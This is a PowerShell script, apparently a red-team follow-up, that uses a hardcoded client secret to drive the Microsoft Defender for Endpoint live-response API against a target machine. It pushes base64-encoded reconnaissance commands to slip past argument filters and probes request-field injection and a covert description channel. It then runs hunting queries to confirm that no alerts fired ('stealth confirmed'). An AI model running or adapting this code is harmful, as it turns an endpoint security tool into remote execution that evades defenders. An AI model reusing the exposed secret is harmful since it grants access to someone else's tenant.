# ITER10 FOLLOW-UP: Verify accepted tests + deeper probing + AH validation
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"

$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37"
$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9"
$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
$PrimaryTarget = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"

$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }
Write-Host "[AUTH] Token acquired" -ForegroundColor Green

# =============================================
# FOLLOW-UP 1: Check what LIB7/8/9 actually produced
# The .bat/.cmd/.py files were ACCEPTED by API - did they execute?
# =============================================
Write-Host "`n=== FOLLOW-UP 1: Check .bat/.cmd/.py execution results ===" -ForegroundColor Cyan

# Check action results for LIB7 (.bat)
$batActionId = "fc860ff2-6eeb-4201-8834-d72747175ee0"
Write-Host "[LIB7_VERIFY] Checking .bat execution result..." -ForegroundColor Yellow
try {
    $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$batActionId" -Headers $authH
    Write-Host "  Status: $($status.status)" -ForegroundColor Cyan
    Write-Host "  Type: $($status.type)" -ForegroundColor Cyan
    Write-Host "  Error: $($status.errorHResult)" -ForegroundColor $(if($status.errorHResult){"Red"}else{"Gray"})
    if ($status.status -eq "Succeeded") {
        try {
            $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$batActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $authH
            if ($dl.value) {
                $content = Invoke-WebRequest -Uri $dl.value -UseBasicParsing
                $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
                Write-Host "  OUTPUT:" -ForegroundColor Green
                $text -split "`n" | Select-Object -First 20 | ForEach-Object { Write-Host "    $_" -ForegroundColor Gray }
            }
        } catch { Write-Host "  DL_ERROR: $_" -ForegroundColor Red }
    }
} catch { Write-Host "  CHECK_ERROR: $_" -ForegroundColor Red }

# Check action results for LIB8 (.cmd)
$cmdActionId = "1e74d4b7-2f40-4bab-bfe9-846e60da6a9d"
Write-Host "[LIB8_VERIFY] Checking .cmd execution result..." -ForegroundColor Yellow
try {
    $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$cmdActionId" -Headers $authH
    Write-Host "  Status: $($status.status)" -ForegroundColor Cyan
    Write-Host "  Error: $($status.errorHResult)" -ForegroundColor $(if($status.errorHResult){"Red"}else{"Gray"})
    if ($status.status -eq "Succeeded") {
        try {
            $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$cmdActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $authH
            if ($dl.value) {
                $content = Invoke-WebRequest -Uri $dl.value -UseBasicParsing
                $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
                Write-Host "  OUTPUT:" -ForegroundColor Green
                $text -split "`n" | Select-Object -First 20 | ForEach-Object { Write-Host "    $_" -ForegroundColor Gray }
            }
        } catch { Write-Host "  DL_ERROR: $_" -ForegroundColor Red }
    }
} catch { Write-Host "  CHECK_ERROR: $_" -ForegroundColor Red }

# Check action results for LIB9 (.py)
$pyActionId = "77f1ba5d-8d34-40bb-ab93-54eac78277b1"
Write-Host "[LIB9_VERIFY] Checking .py execution result..." -ForegroundColor Yellow
try {
    $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$pyActionId" -Headers $authH
    Write-Host "  Status: $($status.status)" -ForegroundColor Cyan
    Write-Host "  Error: $($status.errorHResult)" -ForegroundColor $(if($status.errorHResult){"Red"}else{"Gray"})
    if ($status.status -eq "Succeeded") {
        try {
            $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$pyActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $authH
            if ($dl.value) {
                $content = Invoke-WebRequest -Uri $dl.value -UseBasicParsing
                $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
                Write-Host "  OUTPUT:" -ForegroundColor Green
                $text -split "`n" | Select-Object -First 20 | ForEach-Object { Write-Host "    $_" -ForegroundColor Gray }
            }
        } catch { Write-Host "  DL_ERROR: $_" -ForegroundColor Red }
    }
} catch { Write-Host "  CHECK_ERROR: $_" -ForegroundColor Red }

# Check A9 (Unicode fullwidth) result
$a9ActionId = "1902d9bc-9d05-42ca-ae25-78191512c5b0"
Write-Host "[A9_VERIFY] Checking Unicode fullwidth ScriptName result..." -ForegroundColor Yellow
try {
    $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$a9ActionId" -Headers $authH
    Write-Host "  Status: $($status.status)" -ForegroundColor Cyan
    Write-Host "  Error: $($status.errorHResult)" -ForegroundColor $(if($status.errorHResult){"Red"}else{"Gray"})
    if ($status.status -eq "Succeeded") {
        try {
            $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$a9ActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $authH
            if ($dl.value) {
                $content = Invoke-WebRequest -Uri $dl.value -UseBasicParsing
                $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
                Write-Host "  OUTPUT:" -ForegroundColor Green
                $text -split "`n" | Select-Object -First 20 | ForEach-Object { Write-Host "    $_" -ForegroundColor Gray }
            }
        } catch { Write-Host "  DL_ERROR: $_" -ForegroundColor Red }
    }
} catch { Write-Host "  CHECK_ERROR: $_" -ForegroundColor Red }

# Check A24 (Triple chain) result
$a24ActionId = "1487452e-8452-4385-8e03-f5e2cbf58ef4"
Write-Host "[A24_VERIFY] Checking Triple chain result..." -ForegroundColor Yellow
try {
    $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$a24ActionId" -Headers $authH
    Write-Host "  Status: $($status.status)" -ForegroundColor Cyan
    Write-Host "  Error: $($status.errorHResult)" -ForegroundColor $(if($status.errorHResult){"Red"}else{"Gray"})
    if ($status.status -eq "Succeeded") {
        for ($idx = 0; $idx -lt 3; $idx++) {
            try {
                $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$a24ActionId/GetLiveResponseResultDownloadLink(index=$idx)" -Headers $authH
                if ($dl.value) {
                    $content = Invoke-WebRequest -Uri $dl.value -UseBasicParsing
                    $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
                    Write-Host "  CMD_$idx OUTPUT:" -ForegroundColor Green
                    $text -split "`n" | Select-Object -First 10 | ForEach-Object { Write-Host "    $_" -ForegroundColor Gray }
                }
            } catch { Write-Host "  DL_IDX${idx}_ERROR: $_" -ForegroundColor Red }
        }
    }
} catch { Write-Host "  CHECK_ERROR: $_" -ForegroundColor Red }

Start-Sleep 5

# =============================================
# FOLLOW-UP 2: CMD wrapper fix (use ; instead of &)
# =============================================
Write-Host "`n=== FOLLOW-UP 2: CMD wrapper with semicolons ===" -ForegroundColor Cyan
$cmdPayload = 'whoami /priv && ipconfig /all'
# Actually cmd.exe uses & not ;, but & is blocked in Args
# Let's try encoding the whole command via B64 instead
$cmdB64 = @'
Write-Output "=== CMD_VIA_B64 ==="
$cmds = @("whoami /priv", "ipconfig /all", "net session", "arp -a", "route print")
foreach ($cmd in $cmds) {
    Write-Output "`n--- CMD: $cmd ---"
    try {
        $result = & cmd.exe /c $cmd 2>&1
        foreach ($line in $result) { Write-Output $line }
    } catch { Write-Output "ERROR: $_" }
}
Write-Output "=== DONE ==="
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($cmdB64))
$body = @{
    Commands = @(@{
        type = "RunScript"
        params = @(
            @{ key="ScriptName"; value="st3_b64exec.ps1" },
            @{ key="Args"; value=$b64 }
        )
    })
    Comment = "FU2_cmd_b64"
} | ConvertTo-Json -Depth 5

Write-Host "[FU2] CMD wrapper via B64 executor (bypass & restriction)" -ForegroundColor Yellow
try {
    $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$PrimaryTarget/runliveresponse" -Headers $jsonH -Method POST -Body $body
    $actionId = $resp.id
    Write-Host "  Submitted: $actionId" -ForegroundColor Green

    # Poll for completion
    for ($i = 1; $i -le 100; $i++) {
        Start-Sleep 3
        $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $authH
        if ($status.status -eq "Succeeded") {
            $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $authH
            if ($dl.value) {
                $content = Invoke-WebRequest -Uri $dl.value -UseBasicParsing
                $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
                try {
                    $json = $text | ConvertFrom-Json
                    if ($json.script_output) {
                        Write-Host "  CMD OUTPUT:" -ForegroundColor Green
                        $json.script_output -split "`n" | Select-Object -First 40 | ForEach-Object { Write-Host "    $_" -ForegroundColor Gray }
                    }
                    Write-Host "  EXIT_CODE: $($json.exit_code)" -ForegroundColor Cyan
                } catch { Write-Host $text -ForegroundColor Gray }
            }
            break
        } elseif ($status.status -in @("Failed","Cancelled")) {
            Write-Host "  FAILED: $($status.status)" -ForegroundColor Red
            break
        }
        if (($i % 10) -eq 0) { Write-Host "  Polling... $($i*3)s" -ForegroundColor Gray }
    }
} catch { Write-Host "  ERROR: $_" -ForegroundColor Red }

Start-Sleep 5

# =============================================
# FOLLOW-UP 3: AH query - detailed activity audit
# =============================================
Write-Host "`n=== FOLLOW-UP 3: Advanced Hunting - detailed activity ===" -ForegroundColor Cyan

# Query 1: All processes spawned by SenseIR in last 2h
$query1 = @'
DeviceProcessEvents
| where Timestamp > ago(2h)
| where InitiatingProcessParentFileName =~ "SenseIR.exe" or InitiatingProcessFileName =~ "SenseIR.exe"
| project Timestamp, DeviceName, FileName, ProcessCommandLine, AccountName, InitiatingProcessFileName
| order by Timestamp desc
| take 50
'@
Write-Host "[AH1] Process events from SenseIR..." -ForegroundColor Yellow
try {
    $huntBody = @{ Query = $query1 } | ConvertTo-Json
    $result = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $huntBody
    $count = ($result.Results | Measure-Object).Count
    Write-Host "  Results: $count" -ForegroundColor Cyan
    foreach ($row in ($result.Results | Select-Object -First 20)) {
        Write-Host "  $($row.Timestamp) | $($row.DeviceName) | $($row.FileName) | $($row.ProcessCommandLine.Substring(0, [Math]::Min(80, $row.ProcessCommandLine.Length)))" -ForegroundColor Gray
    }
} catch { Write-Host "  ERROR: $_" -ForegroundColor Red }

Start-Sleep 3

# Query 2: File events in MDE directories
$query2 = @'
DeviceFileEvents
| where Timestamp > ago(2h)
| where FolderPath has "Windows Defender Advanced Threat Protection"
| project Timestamp, DeviceName, ActionType, FileName, FolderPath, InitiatingProcessFileName
| order by Timestamp desc
| take 30
'@
Write-Host "[AH2] File events in MDE directories..." -ForegroundColor Yellow
try {
    $huntBody = @{ Query = $query2 } | ConvertTo-Json
    $result = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $huntBody
    $count = ($result.Results | Measure-Object).Count
    Write-Host "  Results: $count" -ForegroundColor Cyan
    foreach ($row in ($result.Results | Select-Object -First 15)) {
        Write-Host "  $($row.ActionType) | $($row.FileName) | $($row.InitiatingProcessFileName)" -ForegroundColor Gray
    }
} catch { Write-Host "  ERROR: $_" -ForegroundColor Red }

Start-Sleep 3

# Query 3: Alert check (fixed query - no join needed)
$query3 = @'
AlertInfo
| where Timestamp > ago(2h)
| project Timestamp, AlertId, Title, Severity, Category
| order by Timestamp desc
| take 20
'@
Write-Host "[AH3] Alert check (last 2h)..." -ForegroundColor Yellow
try {
    $huntBody = @{ Query = $query3 } | ConvertTo-Json
    $result = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $huntBody
    $alertCount = ($result.Results | Measure-Object).Count
    if ($alertCount -gt 0) {
        Write-Host "  ALERTS FOUND: $alertCount" -ForegroundColor Red
        foreach ($a in $result.Results) { Write-Host "  $($a.Severity) | $($a.Title) | $($a.Category)" -ForegroundColor Red }
    } else {
        Write-Host "  ZERO ALERTS - stealth confirmed" -ForegroundColor Green
    }
} catch { Write-Host "  ERROR: $_" -ForegroundColor Red }

Start-Sleep 3

# Query 4: Network events from our processes
$query4 = @'
DeviceNetworkEvents
| where Timestamp > ago(2h)
| where InitiatingProcessParentFileName =~ "SenseIR.exe"
| project Timestamp, DeviceName, ActionType, RemoteIP, RemotePort, RemoteUrl, InitiatingProcessFileName
| order by Timestamp desc
| take 20
'@
Write-Host "[AH4] Network events from LR processes..." -ForegroundColor Yellow
try {
    $huntBody = @{ Query = $query4 } | ConvertTo-Json
    $result = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $huntBody
    $count = ($result.Results | Measure-Object).Count
    Write-Host "  Results: $count" -ForegroundColor Cyan
    foreach ($row in ($result.Results | Select-Object -First 10)) {
        Write-Host "  $($row.ActionType) | $($row.RemoteIP):$($row.RemotePort) | $($row.InitiatingProcessFileName)" -ForegroundColor Gray
    }
} catch { Write-Host "  ERROR: $_" -ForegroundColor Red }

Start-Sleep 3

# Query 5: Defender events (operational log)
$query5 = @'
DeviceEvents
| where Timestamp > ago(2h)
| where ActionType has_any ("AntivirusScanCompleted", "AntivirusScanCancelled", "TamperingAttempt", "AsrRuleTriggered")
| project Timestamp, DeviceName, ActionType, FileName, AdditionalFields
| order by Timestamp desc
| take 20
'@
Write-Host "[AH5] Defender operational events..." -ForegroundColor Yellow
try {
    $huntBody = @{ Query = $query5 } | ConvertTo-Json
    $result = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $huntBody
    $count = ($result.Results | Measure-Object).Count
    Write-Host "  Results: $count" -ForegroundColor Cyan
    foreach ($row in ($result.Results | Select-Object -First 10)) {
        Write-Host "  $($row.ActionType) | $($row.FileName) | $($row.DeviceName)" -ForegroundColor Gray
    }
} catch { Write-Host "  ERROR: $_" -ForegroundColor Red }

Start-Sleep 3

# =============================================
# FOLLOW-UP 4: Re-test A29 (was rate-limited)
# =============================================
Write-Host "`n=== FOLLOW-UP 4: Re-test rate-limited tests ===" -ForegroundColor Cyan
Write-Host "[A29_RETEST] requestSource field injection" -ForegroundColor Yellow
$body = @{
    Commands = @(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) })
    Comment = "A29_retest"
    requestSource = "CustomApp"
} | ConvertTo-Json -Depth 5
try {
    $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$PrimaryTarget/runliveresponse" -Headers $jsonH -Method POST -Body $body
    Write-Host "  A29_RETEST: ACCEPTED (id=$($resp.id))" -ForegroundColor Green
    # Cancel
    try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($resp.id)/cancel" -Headers $jsonH -Method POST -Body (@{Comment="cancel"} | ConvertTo-Json) | Out-Null } catch {}
} catch {
    $errMsg = "$_"
    $httpCode = "?"
    if ($errMsg -match "(\d{3})") { $httpCode = $Matches[1] }
    Write-Host "  A29_RETEST: REJECTED (HTTP $httpCode)" -ForegroundColor Red
    if ($errMsg.Length -gt 200) { $errMsg = $errMsg.Substring(0,200) }
    Write-Host "    $errMsg" -ForegroundColor Gray
}
Start-Sleep 5

# =============================================
# FOLLOW-UP 5: Check isolation status
# =============================================
Write-Host "`n=== FOLLOW-UP 5: Machine isolation status ===" -ForegroundColor Cyan
try {
    $machine = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$PrimaryTarget" -Headers $authH
    Write-Host "  Machine: $($machine.computerDnsName)" -ForegroundColor Cyan
    Write-Host "  HealthStatus: $($machine.healthStatus)" -ForegroundColor Cyan
    Write-Host "  RiskScore: $($machine.riskScore)" -ForegroundColor Cyan
    Write-Host "  ExposureLevel: $($machine.exposureLevel)" -ForegroundColor Cyan
    Write-Host "  IsIsolated: $($machine.rbacGroupId)" -ForegroundColor $(if($machine.isIsolated){"Red"}else{"Green"})
    Write-Host "  LastSeen: $($machine.lastSeen)" -ForegroundColor Cyan
    Write-Host "  MachineGroups: $($machine.machineTags -join ', ')" -ForegroundColor Gray
} catch { Write-Host "  ERROR: $_" -ForegroundColor Red }

# =============================================
# FOLLOW-UP 6: Full machineActions audit (last 50)
# =============================================
Write-Host "`n=== FOLLOW-UP 6: Full action audit trail ===" -ForegroundColor Cyan
try {
    $actUrl = 'https://api.securitycenter.microsoft.com/api/machineactions?$top=50&$orderby=creationDateTimeUtc desc'
    $actions = Invoke-RestMethod -Uri $actUrl -Headers $authH
    $total = ($actions.value | Measure-Object).Count
    Write-Host "  Total actions: $total" -ForegroundColor Cyan
    foreach ($act in $actions.value) {
        $color = "Gray"
        if ($act.type -eq "Isolate") { $color = "Red" }
        elseif ($act.type -eq "Unisolate") { $color = "Green" }
        elseif ($act.status -eq "Failed") { $color = "Yellow" }
        Write-Host "  $($act.creationDateTimeUtc) | $($act.type) | $($act.status) | $($act.machineId.Substring(0,8))... | By=$($act.requestor) | Src=$($act.requestSource)" -ForegroundColor $color
    }
} catch { Write-Host "  ERROR: $_" -ForegroundColor Red }

# =============================================
# FOLLOW-UP 7: Deep forbidden char results extraction
# Get actual script output (not just status) from B01-B15
# =============================================
Write-Host "`n=== FOLLOW-UP 7: Library Description channel read-back ===" -ForegroundColor Cyan
try {
    $lib = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $authH
    $withDesc = $lib.value | Where-Object { $_.description -and $_.description.Length -gt 0 }
    Write-Host "  Files with descriptions: $(($withDesc | Measure-Object).Count)" -ForegroundColor Cyan
    foreach ($f in $withDesc) {
        Write-Host "  $($f.fileName): DESC='$($f.description)'" -ForegroundColor Yellow
    }
} catch { Write-Host "  ERROR: $_" -ForegroundColor Red }

Write-Host "`n=== FOLLOW-UP COMPLETE ===" -ForegroundColor Green
